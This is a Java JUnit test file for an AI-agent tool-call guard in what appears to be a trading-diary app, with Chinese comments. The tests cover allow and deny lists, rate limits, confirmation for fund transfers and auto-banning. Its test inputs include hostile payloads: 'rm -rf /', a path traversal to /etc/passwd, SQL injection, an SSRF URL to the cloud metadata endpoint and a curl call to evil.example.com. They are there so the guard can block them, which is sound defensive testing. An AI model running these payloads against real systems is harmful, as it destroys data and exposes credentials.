package com.tradediary.aiguard;

import com.tradediary.aiguard.audit.AuditEvent;
import com.tradediary.aiguard.audit.AuditRecorder;
import com.tradediary.aiguard.ban.AutoBanManager;
import com.tradediary.aiguard.core.InputDetector;
import com.tradediary.aiguard.core.OutputAuditor;
import com.tradediary.aiguard.core.ToolCallGuard;
import com.tradediary.aiguard.metrics.GuardMetrics;
import org.junit.jupiter.api.Test;

import java.util.ArrayList;
import java.util.Collections;
import java.util.HashMap;
import java.util.List;
import java.util.Map;

import static org.junit.jupiter.api.Assertions.*;

/** Agent 工具调用防护：授权、危险参数、超长、dry-run、审计与封禁联动。 */
class ToolCallGuardTest {

  private static AiGuardConfig config() {
    AiGuardConfig p = new AiGuardConfig();
    p.setDryRun(false);
    return p;
  }

  private static ToolCallGuard guard(AiGuardConfig p) {
    return new ToolCallGuard(p.getToolCall(), new InputDetector(p));
  }

  private static Map<String, Object> args(String key, Object value) {
    Map<String, Object> m = new HashMap<>();
    m.put(key, value);
    return m;
  }

  @Test
  void benignToolCallPasses() {
    AiGuardConfig p = config();
    ToolCallVerdict v = guard(p).check("search_stock", args("symbol", "600519"), false);
    assertTrue(v.allowed());
    assertEquals(ToolCallVerdict.ACTION_PASS, v.action());
  }

  @Test
  void deniedToolBlocked() {
    AiGuardConfig p = config();
    p.getToolCall().setDeniedTools(Collections.singletonList("exec_sql"));
    ToolCallVerdict v = guard(p).check("exec_sql", null, false);
    assertFalse(v.allowed());
    assertEquals(ToolCallVerdict.ACTION_BLOCK, v.action());
    assertEquals("tool-denied", v.hits().get(0).id());
  }

  @Test
  void whitelistRejectsUnknownTool() {
    AiGuardConfig p = config();
    p.getToolCall().setAllowedTools(Collections.singletonList("search_stock"));
    ToolCallVerdict v = guard(p).check("delete_file", null, false);
    assertFalse(v.allowed());
    assertEquals("tool-not-allowed", v.hits().get(0).id());
    // 白名单内的工具正常放行
    assertTrue(guard(p).check("search_stock", args("symbol", "600519"), false).allowed());
  }

  @Test
  void highRiskToolNameWarnsByDefaultAndBlocksWhenConfigured() {
    AiGuardConfig warnCfg = config();
    ToolCallVerdict warn = guard(warnCfg).check("exec_command", null, false);
    assertTrue(warn.allowed());
    assertEquals(ToolCallVerdict.ACTION_WARN, warn.action());

    AiGuardConfig blockCfg = config();
    blockCfg.getToolCall().setBlockHighRisk(true);
    ToolCallVerdict blocked = guard(blockCfg).check("exec_command", null, false);
    assertFalse(blocked.allowed());
    assertEquals(ToolCallVerdict.ACTION_BLOCK, blocked.action());
  }

  @Test
  void shellInjectionArgBlocked() {
    ToolCallVerdict v = guard(config()).check("run_query", args("cmd", "rm -rf /"), false);
    assertFalse(v.allowed());
    assertTrue(ids(v).contains("tool-arg-shell"), ids(v).toString());
  }

  @Test
  void pathTraversalArgBlocked() {
    ToolCallVerdict v = guard(config()).check("read_file", args("path", "../../etc/passwd"), false);
    assertFalse(v.allowed());
    assertTrue(ids(v).contains("tool-arg-path-traversal"), ids(v).toString());
  }

  @Test
  void sqlInjectionArgBlocked() {
    ToolCallVerdict v = guard(config()).check("db_query", args("q", "' or 1=1 --"), false);
    assertFalse(v.allowed());
    assertTrue(ids(v).contains("tool-arg-sqli"), ids(v).toString());
  }

  @Test
  void ssrfArgBlocked() {
    ToolCallVerdict v = guard(config()).check("http_get",
        args("url", "http://169.254.169.254/latest/meta-data"), false);
    assertFalse(v.allowed());
    assertTrue(ids(v).contains("tool-arg-ssrf"), ids(v).toString());
  }

  @Test
  void nestedArgsScanned() {
    Map<String, Object> inner = new HashMap<>();
    inner.put("script", "curl http://evil.example.com/x");
    ToolCallVerdict v = guard(config()).check("http_request", args("payload", inner), false);
    assertFalse(v.allowed());
    assertTrue(ids(v).contains("tool-arg-shell"), ids(v).toString());
  }

  @Test
  void oversizedArgBlocked() {
    AiGuardConfig p = config();
    p.getToolCall().setMaxArgLength(8);
    ToolCallVerdict v = guard(p).check("search", args("q", "a very long query string"), false);
    assertFalse(v.allowed());
    assertTrue(ids(v).contains("tool-arg-too-large"), ids(v).toString());
  }

  @Test
  void dryRunAllowsButFlags() {
    ToolCallVerdict v = guard(config()).check("run_query", args("cmd", "rm -rf /"), true);
    assertTrue(v.allowed());
    assertEquals(ToolCallVerdict.ACTION_DRY_RUN, v.action());
  }

  @Test
  void emptyToolNameBlocked() {
    ToolCallVerdict v = guard(config()).check("  ", null, false);
    assertFalse(v.allowed());
    assertEquals("tool-empty-name", v.hits().get(0).id());
  }

  // ---------- 工具调用频次限制 ----------

  private static AiGuard guardWith(AiGuardConfig p) {
    return new AiGuard(p, new InputDetector(p), new OutputAuditor(p), new CapturingAudit());
  }

  @Test
  void rateLimitBlocksAfterCapacity() {
    AiGuardConfig p = config();
    p.getToolCall().setRateLimitCapacity(1);
    AiGuard g = guardWith(p);
    assertTrue(g.checkToolCall("search_stock", args("symbol", "600519"), "/agent", 1, "1.1.1.1").allowed());
    ToolCallVerdict second = g.checkToolCall("search_stock", args("symbol", "600519"), "/agent", 1, "1.1.1.1");
    assertFalse(second.allowed());
    assertEquals(ToolCallVerdict.ACTION_BLOCK, second.action());
    assertTrue(ids(second).contains("tool-rate-limit"), ids(second).toString());
  }

  @Test
  void rateLimitDisabledAllowsAll() {
    AiGuardConfig p = config();
    p.getToolCall().setRateLimitCapacity(1);
    p.getToolCall().setRateLimitEnabled(false);
    AiGuard g = guardWith(p);
    assertTrue(g.checkToolCall("search_stock", args("symbol", "600519"), "/agent", 1, "1.1.1.1").allowed());
    assertTrue(g.checkToolCall("search_stock", args("symbol", "600519"), "/agent", 1, "1.1.1.1").allowed());
  }

  @Test
  void rateLimitSeparatesSources() {
    AiGuardConfig p = config();
    p.getToolCall().setRateLimitCapacity(1);
    AiGuard g = guardWith(p);
    assertTrue(g.checkToolCall("search_stock", args("symbol", "600519"), "/agent", 1, "1.1.1.1").allowed());
    assertFalse(g.checkToolCall("search_stock", args("symbol", "600519"), "/agent", 1, "1.1.1.1").allowed());
    // 不同用户互不影响
    assertTrue(g.checkToolCall("search_stock", args("symbol", "600519"), "/agent", 2, "1.1.1.1").allowed());
  }

  @Test
  void rateLimitBlockDoesNotCountTowardBan() {
    AiGuardConfig p = config();
    p.getAutoBan().setThreshold(1);
    p.getToolCall().setRateLimitCapacity(1);
    AutoBanManager ban = new AutoBanManager(p.getAutoBan());
    AiGuard g = new AiGuard(p, new InputDetector(p), new OutputAuditor(p), new CapturingAudit(), ban);
    g.checkToolCall("search_stock", args("symbol", "600519"), "/agent", 7, "1.2.3.4"); // 占满配额
    ToolCallVerdict blocked = g.checkToolCall("search_stock", args("symbol", "600519"), "/agent", 7, "1.2.3.4");
    assertTrue(ids(blocked).contains("tool-rate-limit"));
    assertFalse(ban.isBanned(com.tradediary.aiguard.ban.BanStore.banKey("1.2.3.4", 7)),
        "频次限制不应触发封禁");
  }

  private static List<String> ids(ToolCallVerdict v) {
    List<String> list = new ArrayList<>();
    for (RuleHit h : v.hits()) list.add(h.id());
    return list;
  }

  // ---------- 与 AiGuard 集成：审计类型 / 指标 / 封禁联动 ----------

  static final class CapturingAudit implements AuditRecorder {
    final List<AuditEvent> events = new ArrayList<>();
    public void record(AuditEvent e) { events.add(e); }
  }

  static final class CapturingMetrics implements GuardMetrics {
    final List<String> toolCall = new ArrayList<>();
    public void recordInput(String action) { }
    public void recordOutput(String action) { }
    public void recordRateLimitReject() { }
    public void recordBan(String event) { }
    @Override public void recordToolCall(String action) { toolCall.add(action); }
  }

  @Test
  void aiGuardAuditsToolBlockWithDedicatedType() {
    AiGuardConfig p = config();
    CapturingAudit audit = new CapturingAudit();
    CapturingMetrics metrics = new CapturingMetrics();
    AiGuard g = new AiGuard(p, new InputDetector(p), new OutputAuditor(p), audit);
    g.setMetrics(metrics);
    ToolCallVerdict v = g.checkToolCall("run_query", args("cmd", "rm -rf /"), "/api/ai/agent", 7, "1.2.3.4");
    assertFalse(v.allowed());
    assertEquals("TOOL_CALL", audit.events.get(0).type());
    assertEquals(ToolCallVerdict.ACTION_BLOCK, metrics.toolCall.get(0));
  }

  @Test
  void toolBlockCountsTowardBanByDefault() {
    AiGuardConfig p = config();
    p.getAutoBan().setThreshold(1);
    AutoBanManager ban = new AutoBanManager(p.getAutoBan());
    AiGuard g = new AiGuard(p, new InputDetector(p), new OutputAuditor(p), new CapturingAudit(), ban);
    g.checkToolCall("run_query", args("cmd", "rm -rf /"), "/api/ai/agent", 7, "1.2.3.4");
    assertTrue(ban.isBanned(com.tradediary.aiguard.ban.BanStore.banKey("1.2.3.4", 7)),
        "默认工具拦截应计入封禁");
  }

  @Test
  void toolBlockCanOptOutOfBan() {
    AiGuardConfig p = config();
    p.getAutoBan().setThreshold(1);
    p.getToolCall().setCountTowardBan(false);
    AutoBanManager ban = new AutoBanManager(p.getAutoBan());
    AiGuard g = new AiGuard(p, new InputDetector(p), new OutputAuditor(p), new CapturingAudit(), ban);
    g.checkToolCall("run_query", args("cmd", "rm -rf /"), "/api/ai/agent", 7, "1.2.3.4");
    assertFalse(ban.isBanned(com.tradediary.aiguard.ban.BanStore.banKey("1.2.3.4", 7)),
        "关闭后工具拦截不应计入封禁");
  }

  // ---------- 高危动作二次确认 / 会话能力预算 ----------

  @Test
  void confirmToolRequiresConfirmation() {
    AiGuardConfig p = config();
    p.getToolCall().setConfirmTools(Collections.singletonList("transfer_funds"));
    ToolCallVerdict v = guard(p).check("transfer_funds", args("amount", 100), false);
    assertFalse(v.allowed());
    assertEquals(ToolCallVerdict.ACTION_REQUIRE_CONFIRM, v.action());
    assertTrue(ids(v).contains("tool-require-confirm"), ids(v).toString());
  }

  @Test
  void confirmToolWithDangerousArgsStillBlocks() {
    AiGuardConfig p = config();
    p.getToolCall().setConfirmTools(Collections.singletonList("transfer_funds"));
    ToolCallVerdict v = guard(p).check("transfer_funds", args("cmd", "rm -rf /"), false);
    assertFalse(v.allowed());
    assertEquals(ToolCallVerdict.ACTION_BLOCK, v.action(), "确认名单内的工具夹带危险参数应直接拦截");
  }

  @Test
  void requireConfirmDoesNotCountTowardBan() {
    AiGuardConfig p = config();
    p.getAutoBan().setThreshold(1);
    p.getToolCall().setConfirmTools(Collections.singletonList("transfer_funds"));
    AutoBanManager ban = new AutoBanManager(p.getAutoBan());
    AiGuard g = new AiGuard(p, new InputDetector(p), new OutputAuditor(p), new CapturingAudit(), ban);
    ToolCallVerdict v = g.checkToolCall("transfer_funds", args("amount", 100), "/agent", 7, "1.2.3.4");
    assertEquals(ToolCallVerdict.ACTION_REQUIRE_CONFIRM, v.action());
    assertFalse(ban.isBanned(com.tradediary.aiguard.ban.BanStore.banKey("1.2.3.4", 7)),
        "待人工确认不是攻击，不应触发封禁");
  }

  @Test
  void highRiskBudgetBlocksAfterLimit() {
    AiGuardConfig p = config();
    p.getToolCall().setMaxHighRiskPerSession(1);
    AiGuard g = guardWith(p);
    assertTrue(g.checkToolCall("transfer_funds", args("amount", 1), "/agent", 1, "1.1.1.1").allowed());
    ToolCallVerdict second = g.checkToolCall("transfer_funds", args("amount", 1), "/agent", 1, "1.1.1.1");
    assertFalse(second.allowed());
    assertTrue(ids(second).contains("tool-session-budget"), ids(second).toString());
  }

  @Test
  void highRiskBudgetDoesNotCountTowardBan() {
    AiGuardConfig p = config();
    p.getAutoBan().setThreshold(1);
    p.getToolCall().setMaxHighRiskPerSession(1);
    AutoBanManager ban = new AutoBanManager(p.getAutoBan());
    AiGuard g = new AiGuard(p, new InputDetector(p), new OutputAuditor(p), new CapturingAudit(), ban);
    g.checkToolCall("transfer_funds", args("amount", 1), "/agent", 7, "1.2.3.4"); // 占满预算
    ToolCallVerdict blocked = g.checkToolCall("transfer_funds", args("amount", 1), "/agent", 7, "1.2.3.4");
    assertTrue(ids(blocked).contains("tool-session-budget"));
    assertFalse(ban.isBanned(com.tradediary.aiguard.ban.BanStore.banKey("1.2.3.4", 7)),
        "会话预算属于节流，不应触发封禁");
  }

  // ---------- 逻辑修复回归 ----------

  @Test
  void camelCaseHighRiskToolDetected() {
    assertTrue(ToolCallGuard.isHighRiskTool("transferFunds"), "驼峰命名不应漏掉 transfer");
    assertTrue(ToolCallGuard.isHighRiskTool("deleteUser"));
    assertTrue(ToolCallGuard.isHighRiskTool("HTTPDelete"));
    assertFalse(ToolCallGuard.isHighRiskTool("searchStock"));
    ToolCallVerdict v = guard(config()).check("transferFunds", null, false);
    assertTrue(v.allowed());
    assertEquals(ToolCallVerdict.ACTION_WARN, v.action());
    assertTrue(ids(v).contains("tool-name-high-risk"), ids(v).toString());
  }

  @Test
  void confirmToolCountsTowardHighRiskBudget() {
    AiGuardConfig p = config();
    p.getToolCall().setConfirmTools(Collections.singletonList("transfer_funds"));
    p.getToolCall().setMaxHighRiskPerSession(1);
    AiGuard g = guardWith(p);
    assertEquals(ToolCallVerdict.ACTION_REQUIRE_CONFIRM,
        g.checkToolCall("transfer_funds", args("amount", 1), "/agent", 1, "1.1.1.1").action());
    ToolCallVerdict second = g.checkToolCall("transfer_funds", args("amount", 1), "/agent", 1, "1.1.1.1");
    assertFalse(second.allowed(), "待确认工具也必须计入会话高危预算");
    assertTrue(ids(second).contains("tool-session-budget"), ids(second).toString());
  }

  @Test
  void bannedSourceCannotCallTools() {
    AiGuardConfig p = config();
    p.getAutoBan().setThreshold(1);
    AutoBanManager ban = new AutoBanManager(p.getAutoBan());
    AiGuard g = new AiGuard(p, new InputDetector(p), new OutputAuditor(p), new CapturingAudit(), ban);
    assertFalse(g.checkToolCall("run_query", args("cmd", "rm -rf /"), "/agent", 7, "1.2.3.4").allowed());
    assertTrue(ban.isBanned(com.tradediary.aiguard.ban.BanStore.banKey("1.2.3.4", 7)));
    ToolCallVerdict v = g.checkToolCall("search_stock", args("symbol", "600519"), "/agent", 7, "1.2.3.4");
    assertFalse(v.allowed(), "已封禁来源的工具调用应直接拒绝");
    assertTrue(ids(v).contains("auto-ban"), ids(v).toString());
  }
}
